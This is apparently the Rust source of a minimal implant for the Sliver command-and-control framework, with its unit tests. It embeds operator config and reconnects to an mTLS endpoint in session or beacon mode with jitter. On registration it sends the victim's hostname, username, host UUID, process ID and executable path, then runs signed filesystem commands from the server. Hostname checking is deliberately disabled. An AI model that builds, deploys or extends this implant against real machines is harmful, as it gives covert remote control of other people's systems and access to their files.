mod beacon;
mod fs;
mod os_info;
mod wire;

use std::error::Error;
use std::sync::OnceLock;
use std::time::Duration;

use base64::Engine;
use futures::future::poll_fn;
use futures::io::{AsyncReadExt, AsyncWriteExt};
use purecrypto::ec::{BoxedEcdsaPrivateKey, Ed25519PrivateKey, Ed25519PublicKey, Ed25519Signature};
#[cfg(test)]
use purecrypto::rng::OsRng;
use purecrypto::tls::tokio::TlsStream;
use purecrypto::tls::{
    Config as TlsConfig, Connection as TlsConnection, RootCertStore, SigningKey,
};
use purecrypto::x509::Certificate;
use serde::Deserialize;
use tokio::net::TcpStream;
use tokio::sync::{mpsc, oneshot};
use tokio::time::timeout;
use tokio_util::compat::TokioAsyncReadCompatExt;
use yamux::{Config as YamuxConfig, Connection, Mode, Stream};

use wire::{Envelope, MSG_PING, MSG_REGISTER};

type BoxError = Box<dyn Error + Send + Sync>;
type Result<T> = std::result::Result<T, BoxError>;

const MINISIGN_EDDSA: u16 = 0x6445;
const SIGNATURE_HEADER_SIZE: usize = 2 + 8 + 64;
const MAX_ENVELOPE_BYTES: usize = 4 << 20;

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct Config {
    name: String,
    endpoint: String,
    reconnect_seconds: u64,
    mode: String,
    beacon_interval_seconds: u64,
    beacon_jitter_seconds: u64,
    #[serde(rename = "targetOS")]
    target_os: String,
    target_arch: String,
    envelope_signing_seed: String,
    #[serde(rename = "peerSigningKeyID")]
    peer_signing_key_id: String,
    minisign_server_public_key: String,
    #[serde(rename = "mtlsCACert")]
    mtls_ca_cert: String,
    mtls_cert: String,
    mtls_key: String,
}

struct SigningIdentity {
    key: Ed25519PrivateKey,
    id: [u8; 8],
}

#[derive(Clone, Copy)]
struct VerifyingIdentity {
    key: [u8; 32],
    id: [u8; 8],
}

#[tokio::main]
async fn main() {
    let config: Config = serde_json::from_str(include_str!("../config.json"))
        .expect("invalid embedded minimal core configuration");
    if config.name.is_empty()
        || config.reconnect_seconds == 0
        || config.reconnect_seconds > 9_223_372_036
        || !(config.mode == "session" || config.mode == "beacon")
        || (config.mode == "beacon"
            && (config.beacon_interval_seconds == 0
                || config.beacon_interval_seconds > 9_223_372_036
                || config.beacon_jitter_seconds > 9_223_372_036
                || config.beacon_interval_seconds + config.beacon_jitter_seconds > 9_223_372_036))
    {
        panic!("invalid embedded minimal core configuration");
    }
    let peer = signing_identity(&config).expect("invalid peer signing key");
    let server = verifying_identity(&config).expect("invalid server signing key");
    loop {
        let result = if config.mode == "beacon" {
            beacon::run(&config, &peer, server).await
        } else {
            connect(&config, &peer, server).await
        };
        if let Err(error) = result {
            eprintln!("zerg mTLS connection ended: {error}");
        }
        tokio::time::sleep(Duration::from_secs(config.reconnect_seconds)).await;
    }
}

async fn connect(config: &Config, peer: &SigningIdentity, server: VerifyingIdentity) -> Result<()> {
    let (host, authority) = endpoint_host(&config.endpoint)?;
    let tls_config = tls_config(config, host)?;
    let tcp = timeout(Duration::from_secs(10), TcpStream::connect(authority)).await??;
    let mut tls = timeout(
        Duration::from_secs(10),
        TlsStream::handshake(TlsConnection::client(&tls_config)?, tcp),
    )
    .await??;
    tokio::io::AsyncWriteExt::write_all(&mut tls, b"MUX/1").await?;
    let mut mux = Connection::new(tls.compat(), YamuxConfig::default(), Mode::Client);

    let registration = registration(config)?;
    let stream = poll_fn(|cx| mux.poll_new_outbound(cx)).await?;
    let frame = signed_frame(
        peer,
        &Envelope {
            id: 0,
            kind: MSG_REGISTER,
            data: registration,
            unknown_message_type: false,
        },
    )?;
    let (registration_tx, mut registration_rx) = oneshot::channel();
    tokio::spawn(async move {
        let _ = registration_tx.send(write_stream(stream, frame).await);
    });

    let (response_tx, mut response_rx) = mpsc::unbounded_channel::<Envelope>();
    let mut registered = false;
    loop {
        tokio::select! {
            result = &mut registration_rx, if !registered => {
                result??;
                registered = true;
            }
            inbound = poll_fn(|cx| mux.poll_next_inbound(cx)) => {
                let stream = inbound.ok_or("mTLS multiplexer closed")??;
                let tx = response_tx.clone();
                tokio::spawn(async move {
                    if let Err(error) = handle_stream(stream, server, tx).await {
                        eprintln!("minimal request failed: {error}");
                    }
                });
            }
            Some(response) = response_rx.recv() => {
                let frame = signed_frame(peer, &response)?;
                let stream = poll_fn(|cx| mux.poll_new_outbound(cx)).await?;
                tokio::spawn(async move {
                    if let Err(error) = write_stream(stream, frame).await {
                        eprintln!("minimal response failed: {error}");
                    }
                });
            }
        }
    }
}

fn endpoint_host(endpoint: &str) -> Result<(&str, &str)> {
    let authority = endpoint
        .strip_prefix("mtls://")
        .ok_or("expected mTLS endpoint")?;
    if authority.is_empty() || authority.contains(['/', '?', '#', '@']) {
        return Err("invalid mTLS endpoint".into());
    }
    let (host, port) = authority.rsplit_once(':').ok_or("missing mTLS port")?;
    let host = host.strip_prefix('[').unwrap_or(host);
    let host = host.strip_suffix(']').unwrap_or(host);
    if host.is_empty() || port.parse::<u16>()? == 0 {
        return Err("invalid mTLS endpoint".into());
    }
    Ok((host, authority))
}

fn tls_config(config: &Config, server_name: &str) -> Result<TlsConfig> {
    let mut roots = RootCertStore::new();
    roots.add_pem(&config.mtls_ca_cert)?;
    let cert = Certificate::from_pem(&config.mtls_cert)?;
    let key = BoxedEcdsaPrivateKey::from_sec1_pem(&config.mtls_key)?;
    Ok(TlsConfig::builder()
        .tls_only()
        .os_rng()
        .roots(roots)
        .server_name(server_name)
        // Sliver signs the listener's bind host, which can differ from the
        // endpoint host (including an empty bind host). Keep chain, validity,
        // and revocation verification against the embedded Sliver CA.
        .verify_hostname(false)
        .try_identity(vec![cert.to_der().to_vec()], SigningKey::Ecdsa(key))?
        .build())
}

fn signing_identity(config: &Config) -> Result<SigningIdentity> {
    let raw =
        base64::engine::general_purpose::STANDARD_NO_PAD.decode(&config.envelope_signing_seed)?;
    let seed: [u8; 32] = raw
        .try_into()
        .map_err(|_| "invalid envelope signing seed length")?;
    let key = Ed25519PrivateKey::from_bytes(seed);
    let raw_id = wire::decode_hex(&config.peer_signing_key_id)?;
    let id: [u8; 8] = raw_id
        .try_into()
        .map_err(|_| "invalid peer signing key ID")?;
    Ok(SigningIdentity { key, id })
}

fn verifying_identity(config: &Config) -> Result<VerifyingIdentity> {
    let lines: Vec<&str> = config.minisign_server_public_key.trim().lines().collect();
    if lines.len() != 2 || !lines[0].starts_with("untrusted comment:") {
        return Err("invalid Minisign public key text".into());
    }
    let raw = base64::engine::general_purpose::STANDARD.decode(lines[1].trim())?;
    if raw.len() != 42 || u16::from_le_bytes(raw[0..2].try_into()?) != MINISIGN_EDDSA {
        return Err("invalid Minisign public key".into());
    }
    Ok(VerifyingIdentity {
        id: raw[2..10].try_into()?,
        key: raw[10..42].try_into()?,
    })
}

fn registration(config: &Config) -> Result<Vec<u8>> {
    static HOST_UUID: OnceLock<String> = OnceLock::new();
    let uuid = HOST_UUID.get_or_init(|| os_info::host_uuid(&config.envelope_signing_seed));
    let mut message = Vec::new();
    wire::put_string(&mut message, 1, &config.name);
    wire::put_string(&mut message, 2, &os_info::hostname());
    wire::put_string(&mut message, 3, uuid);
    wire::put_string(&mut message, 4, &os_info::username());
    wire::put_string(&mut message, 7, &config.target_os);
    wire::put_string(&mut message, 8, &config.target_arch);
    wire::put_number(&mut message, 9, std::process::id() as u64);
    wire::put_string(
        &mut message,
        10,
        &std::env::args().next().unwrap_or_default(),
    );
    wire::put_string(&mut message, 11, &config.endpoint);
    wire::put_string(&mut message, 12, &os_info::version());
    wire::put_number(&mut message, 13, config.reconnect_seconds * 1_000_000_000);
    wire::put_string(&mut message, 18, "en_US");
    Ok(message)
}

async fn write_stream(mut stream: Stream, frame: Vec<u8>) -> Result<()> {
    stream.write_all(&frame).await?;
    stream.close().await?;
    Ok(())
}

async fn handle_stream(
    stream: Stream,
    server: VerifyingIdentity,
    response_tx: mpsc::UnboundedSender<Envelope>,
) -> Result<()> {
    let request = read_signed_envelope(stream, server).await?;
    if request.id == 0 {
        return Ok(());
    }
    let response = handle_request(request)?;
    response_tx.send(response)?;
    Ok(())
}

async fn read_signed_envelope(mut stream: Stream, server: VerifyingIdentity) -> Result<Envelope> {
    let mut header = [0_u8; SIGNATURE_HEADER_SIZE + 4];
    stream.read_exact(&mut header).await?;
    if u16::from_le_bytes(header[0..2].try_into()?) != MINISIGN_EDDSA || header[2..10] != server.id
    {
        return Err("unexpected server signing key".into());
    }
    let size = u32::from_le_bytes(header[SIGNATURE_HEADER_SIZE..].try_into()?) as usize;
    if size == 0 || size > MAX_ENVELOPE_BYTES {
        return Err("invalid request size".into());
    }
    let mut data = vec![0_u8; size];
    stream.read_exact(&mut data).await?;
    let signature = Ed25519Signature::from_bytes(header[10..SIGNATURE_HEADER_SIZE].try_into()?);
    Ed25519PublicKey::from_bytes(server.key)
        .verify(&data, &signature)
        .map_err(|_| "invalid server envelope signature")?;
    let request = wire::parse_envelope(&data)?;
    stream.close().await?;
    Ok(request)
}

fn handle_request(request: Envelope) -> Result<Envelope> {
    let mut response = Envelope {
        id: request.id,
        kind: 0,
        data: Vec::new(),
        unknown_message_type: false,
    };
    if request.kind == MSG_PING {
        let nonce = wire::parse_ping_nonce(&request.data)?;
        wire::put_number(&mut response.data, 1, nonce);
        wire::put_bytes(&mut response.data, 8, &[]);
    } else if let Some((_, data)) = fs::handle(request.kind, &request.data)? {
        response.data = data;
    } else {
        response.unknown_message_type = true;
    }
    Ok(response)
}

fn signed_frame(peer: &SigningIdentity, envelope: &Envelope) -> Result<Vec<u8>> {
    let data = wire::encode_envelope(envelope);
    if data.is_empty() || data.len() > MAX_ENVELOPE_BYTES {
        return Err("invalid outgoing envelope size".into());
    }
    let signature = peer.key.sign(&data);
    let mut frame = Vec::with_capacity(SIGNATURE_HEADER_SIZE + 4 + data.len());
    frame.extend_from_slice(&MINISIGN_EDDSA.to_le_bytes());
    frame.extend_from_slice(&peer.id);
    frame.extend_from_slice(&signature.to_bytes());
    frame.extend_from_slice(&(data.len() as u32).to_le_bytes());
    frame.extend_from_slice(&data);
    Ok(frame)
}

#[cfg(test)]
mod tests {
    use super::*;
    use purecrypto::ec::CurveId;
    use purecrypto::tls::{ClientAuth, ProtocolVersion};
    use purecrypto::x509::{AnyPublicKey, CertSigner, DistinguishedName, Time, Validity};
    use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
    use tokio::net::TcpListener;

    #[test]
    fn registration_keeps_host_identity_across_reconnects() {
        let config = Config {
            name: "identity-test".into(),
            endpoint: "mtls://127.0.0.1:8888".into(),
            reconnect_seconds: 5,
            mode: "session".into(),
            beacon_interval_seconds: 0,
            beacon_jitter_seconds: 0,
            target_os: std::env::consts::OS.into(),
            target_arch: std::env::consts::ARCH.into(),
            envelope_signing_seed: "unique-test-build-secret".into(),
            peer_signing_key_id: String::new(),
            minisign_server_public_key: String::new(),
            mtls_ca_cert: String::new(),
            mtls_cert: String::new(),
            mtls_key: String::new(),
        };
        let first = registration(&config).expect("first registration");
        let second = registration(&config).expect("reconnect registration");
        let first = wire::Message::parse(&first).expect("first registration fields");
        let second = wire::Message::parse(&second).expect("reconnect registration fields");
        let uuid = first.string(3).expect("host UUID");
        assert_eq!(uuid, second.string(3).expect("reconnect host UUID"));
        assert_eq!(os_info::canonical_uuid(uuid).as_deref(), Some(uuid));
        assert!(!first.string(2).expect("hostname").is_empty());
        assert!(!first.string(4).expect("username").is_empty());
    }

    #[derive(serde::Deserialize)]
    struct GoIdentity {
        cert: String,
        key: String,
    }

    #[derive(serde::Deserialize)]
    struct GoCertSet {
        ca: GoIdentity,
        servers: Vec<GoIdentity>,
        servers_mismatch: Vec<GoIdentity>,
        servers_empty: Vec<GoIdentity>,
        clients: Vec<GoIdentity>,
    }

    async fn go_mtls_handshake(
        client_ca: &GoIdentity,
        server_ca: &GoIdentity,
        server: &GoIdentity,
        client: &GoIdentity,
        verify_hostname: bool,
        verification_time: Option<Time>,
        protocol_version: Option<ProtocolVersion>,
    ) -> (
        std::result::Result<(), String>,
        std::result::Result<(), String>,
    ) {
        let fixture = Config {
            name: "minimal-go-issued".into(),
            endpoint: "mtls://127.0.0.1:1".into(),
            reconnect_seconds: 1,
            mode: "session".into(),
            beacon_interval_seconds: 0,
            beacon_jitter_seconds: 0,
            target_os: "linux".into(),
            target_arch: "amd64".into(),
            envelope_signing_seed: String::new(),
            peer_signing_key_id: String::new(),
            minisign_server_public_key: String::new(),
            mtls_ca_cert: client_ca.cert.clone(),
            mtls_cert: client.cert.clone(),
            mtls_key: client.key.clone(),
        };
        let mut client_config = tls_config(&fixture, "127.0.0.1").expect("client TLS config");
        client_config.verify_hostname = verify_hostname;
        client_config.verification_time = verification_time;
        if let Some(version) = protocol_version {
            client_config.min_version = version;
            client_config.max_version = version;
        }
        let mut roots = RootCertStore::new();
        roots.add_pem(&server_ca.cert).expect("server CA root");
        let server_cert = Certificate::from_pem(&server.cert).expect("server cert");
        let server_key = BoxedEcdsaPrivateKey::from_sec1_pem(&server.key).expect("server key");
        let mut server_config = TlsConfig::builder()
            .tls_only()
            .os_rng()
            .try_identity(
                vec![server_cert.to_der().to_vec()],
                SigningKey::Ecdsa(server_key),
            )
            .expect("server identity")
            .client_auth(ClientAuth::new(roots, true))
            .build();
        if let Some(version) = protocol_version {
            server_config.min_version = version;
            server_config.max_version = version;
        }
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("listen");
        let address = listener.local_addr().expect("listener address");
        let server_task = tokio::spawn(async move {
            let (tcp, _) = listener.accept().await.expect("accept");
            let conn = TlsConnection::server(&server_config).expect("server connection");
            TlsStream::handshake(conn, tcp)
                .await
                .map(|_| ())
                .map_err(|error| error.to_string())
        });
        let tcp = TcpStream::connect(address).await.expect("connect");
        let conn = TlsConnection::client(&client_config).expect("client connection");
        let client_result = timeout(Duration::from_secs(10), TlsStream::handshake(conn, tcp))
            .await
            .expect("client handshake timed out")
            .map(|_| ())
            .map_err(|error| error.to_string());
        let server_result = timeout(Duration::from_secs(10), server_task)
            .await
            .expect("server handshake timed out")
            .expect("server task");
        (client_result, server_result)
    }

    #[tokio::test]
    async fn go_issued_certificates_mtls() {
        let fixtures: Vec<GoCertSet> =
            serde_json::from_str(include_str!("../tests/fixtures/go-issued-certs.json"))
                .expect("Go-issued certificate fixtures");
        assert!(TlsConfig::default().verify_hostname);
        for (ca_index, set) in fixtures.iter().enumerate() {
            for server_index in 0..3 {
                for (client_index, client) in set.clients.iter().enumerate() {
                    for (kind, server) in [
                        ("matching", &set.servers[server_index]),
                        ("bind-address", &set.servers_mismatch[server_index]),
                        ("empty-bind", &set.servers_empty[server_index]),
                    ] {
                        let (client_result, server_result) =
                            go_mtls_handshake(&set.ca, &set.ca, server, client, false, None, None)
                                .await;
                        assert!(
                            client_result.is_ok() && server_result.is_ok(),
                            "{kind} Go-issued mTLS failed for CA P{}, server P{}, client P{}: client={client_result:?}; server={server_result:?}",
                            [256, 384, 521][ca_index],
                            [256, 384, 521][server_index],
                            [256, 384, 521][client_index],
                        );
                    }
                }
            }
        }
        let set = &fixtures[0];
        for server in [&set.servers_mismatch[0], &set.servers_empty[0]] {
            let (client_result, _) =
                go_mtls_handshake(&set.ca, &set.ca, server, &set.clients[0], true, None, None)
                    .await;
            assert!(
                client_result.is_err(),
                "strict hostname check accepted a mismatched SAN"
            );
            let (client_result, server_result) = go_mtls_handshake(
                &set.ca,
                &set.ca,
                server,
                &set.clients[0],
                false,
                None,
                Some(ProtocolVersion::TLSv1_2),
            )
            .await;
            assert!(
                client_result.is_ok() && server_result.is_ok(),
                "TLS 1.2 refused a Go-issued certificate with a different bind host: client={client_result:?}; server={server_result:?}"
            );
            let (client_result, _) = go_mtls_handshake(
                &set.ca,
                &set.ca,
                server,
                &set.clients[0],
                true,
                None,
                Some(ProtocolVersion::TLSv1_2),
            )
            .await;
            assert!(
                client_result.is_err(),
                "strict TLS 1.2 hostname check accepted a mismatched SAN"
            );
        }
        let (client_result, _) = go_mtls_handshake(
            &fixtures[1].ca,
            &set.ca,
            &set.servers_mismatch[0],
            &set.clients[0],
            false,
            None,
            None,
        )
        .await;
        assert!(client_result.is_err(), "untrusted server CA was accepted");
        let (client_result, _) = go_mtls_handshake(
            &set.ca,
            &set.ca,
            &set.servers_mismatch[0],
            &set.clients[0],
            false,
            Some(Time::utc(2040, 1, 1, 0, 0, 0)),
            None,
        )
        .await;
        assert!(
            client_result.is_err(),
            "expired server certificate was accepted"
        );
    }

    #[tokio::test]
    async fn p521_mtls_client_identity_and_server_chain() {
        let mut rng = OsRng;
        let ca_key = BoxedEcdsaPrivateKey::generate(CurveId::P521, &mut rng);
        let server_key = BoxedEcdsaPrivateKey::generate(CurveId::P521, &mut rng);
        let client_key = BoxedEcdsaPrivateKey::generate(CurveId::P521, &mut rng);
        let ca_name = DistinguishedName::common_name("minimal test CA");
        let server_name = DistinguishedName::common_name("127.0.0.1");
        let client_name = DistinguishedName::common_name("minimal client");
        let validity = Validity::new(
            Time::utc(2024, 1, 1, 0, 0, 0),
            Time::utc(2034, 1, 1, 0, 0, 0),
        );
        let signer = CertSigner::Ecdsa(&ca_key);
        let ca = Certificate::self_signed_general(&signer, &ca_name, &validity, 1, true, &[])
            .expect("P-521 CA");
        let server_cert = Certificate::issue_general(
            &signer,
            &ca_name,
            &server_name,
            &AnyPublicKey::Ecdsa(server_key.public_key()),
            &validity,
            2,
            false,
            &["127.0.0.1"],
        )
        .expect("P-521 server certificate");
        let client_cert = Certificate::issue_general(
            &signer,
            &ca_name,
            &client_name,
            &AnyPublicKey::Ecdsa(client_key.public_key()),
            &validity,
            3,
            false,
            &[],
        )
        .expect("P-521 client certificate");
        let fixture = Config {
            name: "minimal-p521".into(),
            endpoint: "mtls://127.0.0.1:1".into(),
            reconnect_seconds: 1,
            mode: "session".into(),
            beacon_interval_seconds: 0,
            beacon_jitter_seconds: 0,
            target_os: "linux".into(),
            target_arch: "amd64".into(),
            envelope_signing_seed: String::new(),
            peer_signing_key_id: String::new(),
            minisign_server_public_key: String::new(),
            mtls_ca_cert: ca.to_pem(),
            mtls_cert: client_cert.to_pem(),
            mtls_key: client_key.to_sec1_pem(),
        };
        let client_config = tls_config(&fixture, "127.0.0.1").expect("P-521 client config");
        let mut roots = RootCertStore::new();
        roots.add_der(ca.to_der().to_vec()).expect("P-521 CA root");
        let server_config = TlsConfig::builder()
            .tls_only()
            .os_rng()
            .try_identity(
                vec![server_cert.to_der().to_vec()],
                SigningKey::Ecdsa(server_key),
            )
            .expect("P-521 server identity")
            .client_auth(ClientAuth::new(roots, true))
            .build();
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("listen");
        let address = listener.local_addr().expect("listener address");
        let server = tokio::spawn(async move {
            let (tcp, _) = listener.accept().await.expect("accept");
            let conn = TlsConnection::server(&server_config).expect("server connection");
            let mut tls = TlsStream::handshake(conn, tcp)
                .await
                .expect("server handshake");
            let mut message = [0_u8; 4];
            tls.read_exact(&mut message).await.expect("server read");
            assert_eq!(&message, b"ping");
            tls.write_all(b"pong").await.expect("server write");
        });
        let tcp = TcpStream::connect(address).await.expect("connect");
        let conn = TlsConnection::client(&client_config).expect("client connection");
        let mut tls = TlsStream::handshake(conn, tcp)
            .await
            .expect("client handshake");
        tls.write_all(b"ping").await.expect("client write");
        let mut response = [0_u8; 4];
        tls.read_exact(&mut response).await.expect("client read");
        assert_eq!(&response, b"pong");
        server.await.expect("server task");
    }
}
